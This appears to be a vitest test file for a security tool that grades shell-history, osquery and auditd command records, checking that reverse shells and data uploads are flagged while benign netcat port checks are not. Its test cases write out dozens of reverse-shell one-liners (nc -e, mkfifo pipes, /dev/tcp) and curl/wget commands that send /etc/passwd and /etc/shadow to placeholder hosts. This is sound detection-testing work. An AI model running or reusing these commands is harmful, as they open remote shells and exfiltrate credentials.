import { describe, it, expect } from "vitest";
import { shellHistoryGrade } from "../../src/analysis/bashHistoryImport.js";
import { parseOsqueryLog } from "../../src/analysis/osqueryImport.js";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";
import { tradecraftSignal, SUSP_CMD, TRADECRAFT_RULES } from "../../src/analysis/tradecraftRules.js";
import { judgePayload } from "../../src/analysis/linuxPayload.js";
import { reconTechniques, webUploadPattern } from "../../src/analysis/reconTechniques.js";
import { onePassRegex } from "../../src/analysis/onePassRegex.js";
import { OneCommandRegExp } from "../../src/analysis/oneCommand.js";

// An option belongs to a program only inside that program's own command (#4283).

const P = "192.0.2.10";
const U = "http://192.0.2.7/u";

function osquery(cmdline: string) {
  const row = { pid: "1", path: "/usr/bin/x", cmdline, uid: "0" };
  const line = { name: "q", hostIdentifier: "w", unixTime: 1760000000, action: "added", columns: row };
  return parseOsqueryLog(JSON.stringify(line)).events[0];
}

function audit(command: string) {
  const hex = Buffer.from(command).toString("hex").toUpperCase();
  return parseAuditdLog(`type=EXECVE msg=audit(1490451217.272:270): argc=3 a0="sh" a1="-c" a2=${hex}`)
    .events[0];
}

/** Every grader that reads the command, each as the grade it gave before this change. */
function grades(command: string): string {
  const signal = tradecraftSignal("", command);
  return [
    `history=${shellHistoryGrade(command).severity}`,
    `osquery=${osquery(command).severity}`,
    `audit=${audit(command).severity}`,
    `tradecraft=${signal?.weight ?? "-"}`,
    `persistence=${judgePayload(command).reverseShell}`,
  ].join(" ");
}

const row = (history: string, os: string, au: string, tc: string, persist: boolean) =>
  `history=${history} osquery=${os} audit=${au} tradecraft=${tc} persistence=${persist}`;
const FULL = row("High", "High", "Medium", "strong", true);
const NO_TABLE = row("High", "High", "Medium", "-", true);

describe("a real remote shell keeps every grade it had", () => {
  it.each([
    [`nc ${P} 4444 -e /bin/sh`, FULL],
    [`nc -e /bin/sh ${P} 4444`, FULL],
    [`nc -lvnp 4444 -e /bin/bash`, FULL],
    [`nc ${P} 4444 -e`, row("High", "Info", "Medium", "-", false)],
    [`nc -c sh ${P} 4444`, row("High", "High", "Low", "-", false)],
    [`nc ${P} 4444 -c /bin/sh`, row("High", "High", "Low", "-", false)],
    [`ncat ${P} 4444 --exec /bin/bash`, row("High", "High", "Low", "-", true)],
    [`ncat --sh-exec "/bin/bash -i" ${P} 4444`, row("High", "High", "Medium", "-", false)],
    [`ncat ${P} 4444 -e cmd.exe`, row("High", "Info", "Medium", "-", true)],
    [`nc.exe ${P} 4444 -e cmd.exe`, FULL],
    [`"C:\\tools\\nc.exe" ${P} 4444 -e "cmd.exe"`, FULL],
    [`netcat -e /bin/sh ${P} 4444`, NO_TABLE],
    [`busybox nc ${P} 4444 -e /bin/sh`, FULL],
    [`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${P} 4444 >/tmp/f`, NO_TABLE],
    [`rm f; mkfifo f; cat f | sh -i 2>&1 | nc ${P} 4444 > f`, NO_TABLE],
    [`mkfifo /tmp/p; nc ${P} 4444 0</tmp/p | /bin/sh >/tmp/p 2>&1`, row("High", "Info", "Low", "-", false)],
    [
      `mkfifo /tmp/f; /bin/bash -i < /tmp/f 2>&1 | openssl s_client -connect ${P}:4444 > /tmp/f`,
      row("High", "High", "Medium", "-", false),
    ],
    [`bash -i >& /dev/tcp/${P}/4444 0>&1`, NO_TABLE],
    [`cat /dev/tcp/${P}/4444 | sh`, row("High", "Info", "Medium", "-", true)],
    [`nc $(dig +short h.example | head -1) 4444 -e /bin/sh`, row("High", "High", "Medium", "strong", true)],
    [`nc -w 3 \`cat h.txt | head -1\` 4444 -e /bin/sh`, row("High", "High", "Medium", "strong", true)],
    [`nc ${P} 4444 2>&1 -e /bin/sh`, FULL],
    [`nc ${P} 4444 -e '/bin/sh'`, FULL],
    [`ssh h "nc ${P} 4444 -e /bin/sh"`, FULL],
    [`sh -c "cd /tmp; nc ${P} 4444 -e /bin/sh"`, FULL],
    [`bash -c \\"nc ${P} 4444 -e /bin/sh\\"`, FULL],
    [`echo "use nc" ; nc ${P} 4444 -e /bin/sh`, FULL],
    [`nc ${P} 4444 \\\n-e /bin/sh`, FULL],
  ])("%s", (command, expected) => {
    expect(grades(command)).toBe(expected);
  });
});

describe("an option of a later command is not an option of nc", () => {
  it.each([
    "nc -zv db01 22 && echo -e ok",
    "nc -zv db01 22; echo -e ok",
    "nc -zv db01 22 ;echo -e ok",
    "nc -zv db01 22 || echo -e ok",
    "nc -zv db01 22 & echo -e ok",
    "nc -h 2>&1 | grep -e OK",
    "nc -zv db01 22; rc=$?; echo -e $rc",
    'ssh h "nc -zv db01 22 && echo -e ok"',
    'echo "test with nc" && echo -e ok',
    "until nc -z db 5432; do echo -e waiting; sleep 1; done; exec /bin/sh /app/start.sh",
  ])("%s", (command) => {
    expect(shellHistoryGrade(command).severity).toBe("Info");
    expect(osquery(command).severity).toBe("Info");
    expect(audit(command).mitreTechniques ?? []).not.toContain("T1571");
    expect(tradecraftSignal("", command)).toBeNull();
    expect(judgePayload(command).reverseShell).toBe(false);
  });

  // The known limit: a bare `;` also stands inside an unquoted value (`;type=`), so it is read over.
  it("still reads over a `;` with no space on either side", () => {
    expect(shellHistoryGrade("nc -zv db01 22;echo -e ok").severity).toBe("High");
  });
});

// A quoted shell body and a script of several lines in one audit row (#4288).
const SHELL = `nc ${P} 4444 -e /bin/sh`;

describe("a port check inside a quoted shell command is not a remote shell", () => {
  it.each([
    'sh -c "nc -zv db01 22" && echo -e "ok"',
    "sh -c 'nc -zv db01 22' && echo -e 'ok'",
    'sh -c "nc -zv db01 22"; echo -e "ok"',
    'sh -c "nc -zv db01 22" >/dev/null 2>&1 && echo -e ok "x"',
    '(sh -c "nc -zv db01 22") || echo -e "no"',
    'timeout 2 bash -c "nc -zv db01 22" || echo -e "down"',
    'sh -lc "nc -zv db01 22" | grep -e "open"',
    'sh -c "nc -zv db01 22" && echo -e "start /bin/sh"',
    'sh -c "nc -zv \\"$H\\" $(cat port)" && echo -e "ok"',
  ])("%s", (command) => {
    expect(shellHistoryGrade(command).severity).toBe("Info");
    expect(osquery(command).severity).toBe("Info");
    expect(audit(command).mitreTechniques ?? []).not.toContain("T1571");
    expect(tradecraftSignal("", command)).toBeNull();
    expect(judgePayload(command).reverseShell).toBe(false);
  });

  it("does not read a later command's option as an upload", () => {
    expect(isUpload(`sh -c "curl -s ${U}" | grep -F "a=1"`)).toBe(false);
  });

  it.each([`sh -c 'curl -T /tmp/a ${U}'`, `bash -c "curl -F f=@/etc/passwd ${U}" && echo "ok"`])(
    "keeps an upload inside the body: %s",
    (command) => {
      expect(isUpload(command)).toBe(true);
    },
  );
});

describe("a real shell in or around a quoted command stays one", () => {
  it.each([
    `sh -c "${SHELL}"`,
    `sh -c "${SHELL}" && echo -e "ok"`,
    `bash -c 'nc -e /bin/bash ${P} 4444; sleep 1'`,
    `sh -c "rm f; ${SHELL}" && echo -e "ok"`,
    `sh -c "nc \\"$H\\" 4444 -e /bin/sh"`,
    `sh -c "nc "$H" 4444 -e /bin/sh"`,
    `sh -c 'nc '\\''${P}'\\'' 4444 -e /bin/sh'`,
    `sh -c 'nc '"$H"' 4444 -e /bin/sh'`,
    `sh -c "nc $(cat /tmp/h | tr -d " ") 4444 -e /bin/sh"`,
    `sh -c 'nc "$@"' x ${P} 4444 -e /bin/sh`,
    `sh -c "nc $1 $2" x ${P} 4444 -e /bin/sh`,
    `sh -c 'nc ${P} 4444' -e /bin/sh`,
    `sh -c 'nc' ${P} 4444 -e /bin/sh`,
    `sh -c "/tmp/nc" ${P} 4444 -e /bin/sh`,
    `echo don't; sh -c '${SHELL}'`,
    `echo "abc; sh -c "${SHELL}"`,
    `sh -c "echo don't; ${SHELL}"`,
    `sh -c 'echo "abc; ${SHELL}' && echo -e ok`,
    `grep "sh -c " x.log; nc "${P}" 4444 -e /bin/sh`,
    `grep "sh -c " x.log; nc ${P} 4444 -e "/bin/sh"`,
    `x="; ${SHELL}`,
    `sh -c "nc ${P} 4444 \\\n-e /bin/sh"`,
    `sh -a -b -c "${SHELL}"`,
  ])("%s", (command) => {
    expect(shellHistoryGrade(command).severity).toBe("High");
    expect(judgePayload(command).reverseShell).toBe(true);
  });
});

/** A `sh -c` script written as hex, as an EXECVE argument or as the process title. */
function auditScript(script: string, form: "EXECVE" | "PROCTITLE") {
  const hex = (text: string) => Buffer.from(text).toString("hex").toUpperCase();
  const stamp = "msg=audit(1490451217.272:270):";
  const record =
    form === "EXECVE"
      ? `type=EXECVE ${stamp} argc=3 a0="sh" a1="-c" a2=${hex(script)}`
      : `type=PROCTITLE ${stamp} proctitle=${hex(`sh\0-c\0${script}`)}`;
  return parseAuditdLog(record).events[0];
}

describe.each(["EXECVE", "PROCTITLE"] as const)("a script of several lines in one audit %s", (form) => {
  const run = (script: string) => auditScript(script, form);

  it.each([
    "nc -z db01 5432\necho -e ok",
    "nc -z db01 5432\r\necho -e ok",
    "#!/bin/sh\necho don't\nnc -z db01 5432\necho -e ok",
    'nc -z db01 5432\necho -e "ok"',
  ])("is no remote shell for a port check: %j", (script) => {
    expect(run(script).mitreTechniques ?? []).not.toContain("T1571");
  });

  it("is no remote shell for a quoted port check", () => {
    const event = run('sh -c "nc -zv db01 22" && echo -e "ok"');
    expect(event.mitreTechniques ?? []).not.toContain("T1571");
  });

  it.each([
    `${SHELL}\necho done`,
    `cd /tmp\n${SHELL}\necho done`,
    `cd /tmp\nexec ${SHELL}`,
    `echo don't\n${SHELL}`,
    `echo "abc\n${SHELL}`,
    `nc -z db01 22\n${SHELL}`,
    `nc ${P} 4444 \\\n-e /bin/sh`,
    `nc ${P} 4444 \\\r\n-e /bin/sh`,
    `cd /tmp\r\nnc ${P} \\\r\n4444 \\\r\n-e /bin/sh\r\necho done`,
  ])("keeps a real remote shell: %j", (script) => {
    const event = run(script);
    expect(event.mitreTechniques).toContain("T1571");
    expect(event.severity).toBe("Medium");
  });

  it("keeps the row text on one line and counts it with the same command written with spaces", () => {
    const script = "nc -z db01 5432\necho -e ok";
    const spaced = "nc -z db01 5432 echo -e ok";
    expect(run(script).description).toBe(run(spaced).description);
    expect(run(script).description).toContain("cmd=sh -c nc -z db01 5432 echo -e ok");
    expect(run(script).description).not.toContain("\n");
    const record = (serial: number, text: string) =>
      `type=EXECVE msg=audit(1490451217.272:${serial}): argc=3 a0="sh" a1="-c" a2=${Buffer.from(text).toString("hex")}`;
    const rows = parseAuditdLog([record(1, script), record(2, spaced)].join("\n")).events;
    expect(rows.map((e) => e.count)).toEqual([2]);
  });
});

const isUpload = (command: string) => reconTechniques("", command).includes("T1041");

describe("a real upload keeps its grade", () => {
  it.each([
    `curl -F "a=b;type=x" ${U}`,
    `curl -F file=@/tmp/a;type=text/plain ${U}`,
    `curl "${U}?a=1&b=2" -T /tmp/a`,
    `curl ${U}?a=1&b=2 -T /tmp/a`,
    `curl '${U}?a=1&b=2' -F f=@/tmp/a`,
    `curl -H "a | b; c && d" -T /tmp/a ${U}`,
    `curl -A "Mozilla/5.0 (X11; Linux)" -T f ${U}`,
    `"C:\\Windows\\System32\\curl.exe" -H "User-Agent: a (b; c)" -F f=@x ${U}`,
    `curl $(cat u | head -1) -T /tmp/a`,
    `curl \`cat u | head -1\` -T /tmp/a`,
    `curl --data-binary @<(tar c /etc | gzip) ${U}`,
    `curl ${U} 2>&1 -T /tmp/a`,
    `curl ${U} &>/dev/null -T /tmp/a`,
    `tar cz /etc | curl -T - ${U}`,
    `curl --upload-file /tmp/a ${U}`,
    `curl --form f=@a ${U}`,
    `curl -d @/etc/passwd ${U}`,
    `wget -T /tmp/a ${U}`,
    `curl -sSF f=@/etc/passwd ${U}`,
    `curl -sT /tmp/a ${U}`,
    `find . -name a -exec curl -F f=@{} ${U} \\;`,
    `sh -c "curl -H \\"X: a; b\\" -T f ${U}"`,
    `su -c 'curl -T /etc/shadow ${U}'`,
    `curl ${U} \\\n-T /tmp/a`,
    `curl -s ${U} | sort; curl -T /tmp/a ${U}`,
    // A process row that lost its quotes.
    `curl -A Mozilla/5.0 (X11; Linux x86_64) -T /tmp/a ${U}`,
    `curl -H Content-Type: text/plain; charset=utf-8 --data-binary @/tmp/a ${U}`,
  ])("%s", (command) => {
    expect(isUpload(command)).toBe(true);
    expect(SUSP_CMD.test(command)).toBe(true);
    expect(shellHistoryGrade(command).mitre).toContain("T1041");
    expect(["Medium", "High"]).toContain(osquery(command).severity);
  });

  it("keeps the shell history's own `--data @file` form", () => {
    expect(shellHistoryGrade(`curl --data @/etc/passwd ${U}`).mitre).toContain("T1041");
    expect(shellHistoryGrade(`curl ${U} && cat --data @x`).mitre).not.toContain("T1041");
  });
});

// A process row is stored without quotes, so a header's own `;` looks like the end of the command.
describe("an unquoted header with `;` keeps the upload", () => {
  it.each([
    `curl -b sid=a1; csrf=b2 -F file=@/tmp/x.tgz http://203.0.113.5/u`,
    `curl -H Cookie: sid=a1; csrf=b2 -T /tmp/x.tgz http://203.0.113.5/u`,
    `curl -b sid=a1; csrf=b2; theme=c3; __Host-id=d4== -T /tmp/x.tgz ${U}`,
    `curl -b sid=a1; csrf=b2 ${U} -T /tmp/x.tgz`,
    `curl -b sid=a1; csrf=b2 203.0.113.5/u -T /tmp/x.tgz`,
    `curl -H Cookie: sid=a1; path=/; HttpOnly -T /tmp/x.tgz ${U}`,
    `curl -H Cookie: sid=a1; Secure; SameSite=Lax -T /tmp/x.tgz ${U}`,
    `curl -H Accept: text/html; q=0.9 -T /tmp/x.tgz ${U}`,
    `curl -H Accept: text/html; q=0.9, application/xml; q=0.8 -T /tmp/x.tgz ${U}`,
    `curl -H Accept: application/vnd.example+json; v=1 -T /tmp/x.tgz ${U}`,
    `wget -qO- --header Cookie: sid=a1; csrf=b2 --post-file=a -T /tmp/x.tgz ${U}`,
  ])("%s", (command) => {
    expect(isUpload(command)).toBe(true);
    expect(SUSP_CMD.test(command)).toBe(true);
    expect(tradecraftSignal("", command)).not.toBeNull();
    expect(shellHistoryGrade(command).mitre).toContain("T1041");
    expect(osquery(command).severity).toBe("Medium");
  });

  it.each([
    `curl -s ${U}; TMPDIR=/tmp sort -T /tmp x`,
    `curl -s ${U}; f=a.txt; sort -T /tmp x`,
    `curl -s ${U}; rc=$?; tar -T list.txt -cf b.tar`,
    `curl -s ${U}; IFS= read -r a; sort -T /tmp x`,
    `curl -s ${U}; python3.11 job.py -T /tmp`,
  ])("a command after `;` still ends it: %s", (command) => {
    expect(isUpload(command)).toBe(false);
  });
});

describe("an option of the next program does not make a download an upload", () => {
  it.each([
    `curl -s ${U} | sort -T /tmp`,
    `curl -s ${U}|sort -T /tmp`,
    `curl -s ${U}; sort -T /tmp x`,
    `curl ${U} -o a.tar && tar -T list.txt -cf b.tar`,
    `(curl -s ${U}; sort -T /tmp x)`,
    `wget -qO- ${U} | grep -F key=1`,
    `sh -c "curl -s ${U} | sort -T /tmp"`,
  ])("%s", (command) => {
    expect(isUpload(command)).toBe(false);
    expect(SUSP_CMD.test(command)).toBe(false);
    expect(shellHistoryGrade(command).severity).toBe("Low");
    expect(osquery(command).severity).toBe("Info");
  });

  it("stays scoped through onePassRegex", () => {
    const scoped = onePassRegex(webUploadPattern());
    expect(scoped.test(`curl -s ${U} | sort -T /tmp`)).toBe(false);
  });
});

const LENGTH = 200_000;
const long = (part: string) => part.repeat(Math.ceil(LENGTH / part.length));

describe("a long line is read in linear time", () => {
  const scoped = [
    webUploadPattern(),
    webUploadPattern(["--data"]),
    ...TRADECRAFT_RULES.map((rule) => rule.re).filter((re) => re instanceof OneCommandRegExp),
  ];

  it("includes the two rules of the shared table", () => {
    expect(scoped).toHaveLength(4);
  });

  it.each([
    "nc ",
    "curl ",
    "wget -F ",
    "curl -T|",
    "curl -T 1 ",
    "wget -T 1 ",
    "wget curl -T 1 ",
    "nc ; ",
    'nc "',
    "nc '",
    'nc \\"',
    'curl \\"a" ',
    "nc $(",
    "curl `",
    "nc.exe -e ",
    "; a=b",
    "; a=b ",
    "; a=b.c.d",
    ";          ",
    " -sh",
    "bash -bash ",
    "sh -c ",
    'sh -c "',
    "sh -c '",
    'sh -c "$(',
    'sh -c "$(sh -c ")',
    'sh -c "`sh -c "`',
    'sh -c "\\" ',
    'sh -c "nc x" ; ',
    "sh -c 'x' nc ",
  ])("%j", (part) => {
    const line = long(part);
    const started = performance.now();
    for (const text of [line, `curl ${line}`, `nc ${line}`]) {
      for (const re of scoped) re.test(text);
      judgePayload(text);
    }
    expect(performance.now() - started).toBeLessThan(2000);
  });

  // End to end, for the private history and audit rules. A `curl ` line is left out: two older history
  // rules read it in more than linear time.
  it.each(["nc ", "nc ; ", 'nc "', "nc -e "])("history and audit read %j quickly", (part) => {
    const line = long(part);
    const started = performance.now();
    shellHistoryGrade(line);
    audit(line);
    expect(performance.now() - started).toBeLessThan(5000);
  });
});

it("reads a long quoted body", () => {
  const body = `sh -c "${long('a \\" $b $(c) `d` ')}"; echo -e x`;
  const started = performance.now();
  expect(shellHistoryGrade(`nc -z h 22; ${body}`).severity).toBeDefined();
  expect(performance.now() - started).toBeLessThan(5000);
});

// The quoted command given to ssh ends as a `sh -c` script does (#4289).
describe("a port check over ssh", () => {
  it.each([
    `ssh web01 "nc -z db01 5432" && echo -e "ok"`,
    `ssh web01 'nc -z db01 5432' && echo -e "ok"`,
    `ssh -o StrictHostKeyChecking=no -p 22 ops@web01 "nc -z db01 5432"; echo -e ok`,
    `ssh -t ops@web01 "nc -zv db01 22" || echo -e down`,
    `ssh.exe web01 "nc -z db01 5432" 2>&1 | grep -e ok`,
    `ssh web01 "sh -c 'nc -z db01 5432' && echo -e 'ok'"`,
    `ssh web01 "sh -c 'nc -z db01 5432'; echo -e 'done'"`,
    `sh -c "ssh web01 'nc -z db01 5432' && echo -e 'ok'"`,
  ])("is not a remote shell: %s", (command) => {
    expect(shellHistoryGrade(command).severity).not.toBe("High");
    expect(judgePayload(command).reverseShell).toBe(false);
  });

  it.each([
    `ssh web01 "nc -e /bin/sh ${P} 4444"`,
    `ssh web01 "nc ${P} 4444 -e /bin/sh" && echo -e "ok"`,
    `ssh -p 22 ops@web01 'nc ${P} 4444 -e /bin/sh'; echo done`,
    `ssh web01 "nc" ${P} 4444 -e /bin/sh`,
    `ssh web01 'nc ${P} 4444' -e /bin/sh`,
    `ssh -o "ProxyCommand=x" web01 "nc ${P} 4444 -e /bin/sh"`,
    `su -c "nc -z db01 5432" app && echo -e "ok"`,
  ])("stays High: %s", (command) => {
    expect(shellHistoryGrade(command).severity).toBe("High");
  });

  it.each([
    ["spaces", `ssh ${" ".repeat(200_000)}`],
    ["repeated options", `ssh ${"-o a ".repeat(40_000)}`],
    ["repeated names", "ssh a ".repeat(33_000)],
    ["repeated open quotes", 'ssh a "'.repeat(28_000)],
    ["a long host", `ssh ${"a".repeat(200_000)}`],
  ])("reads a long line with %s in linear time", (_name, line) => {
    const start = performance.now();
    // Only the reading of the command: the shell history grade of repeated `ssh a` is slow on its own.
    const rule = new OneCommandRegExp(String.raw`\bnc\b`, /\s-e\b/, "-e");
    rule.test(`nc -z db01 1 ${line}`);
    expect(performance.now() - start).toBeLessThan(5000);
  });
});
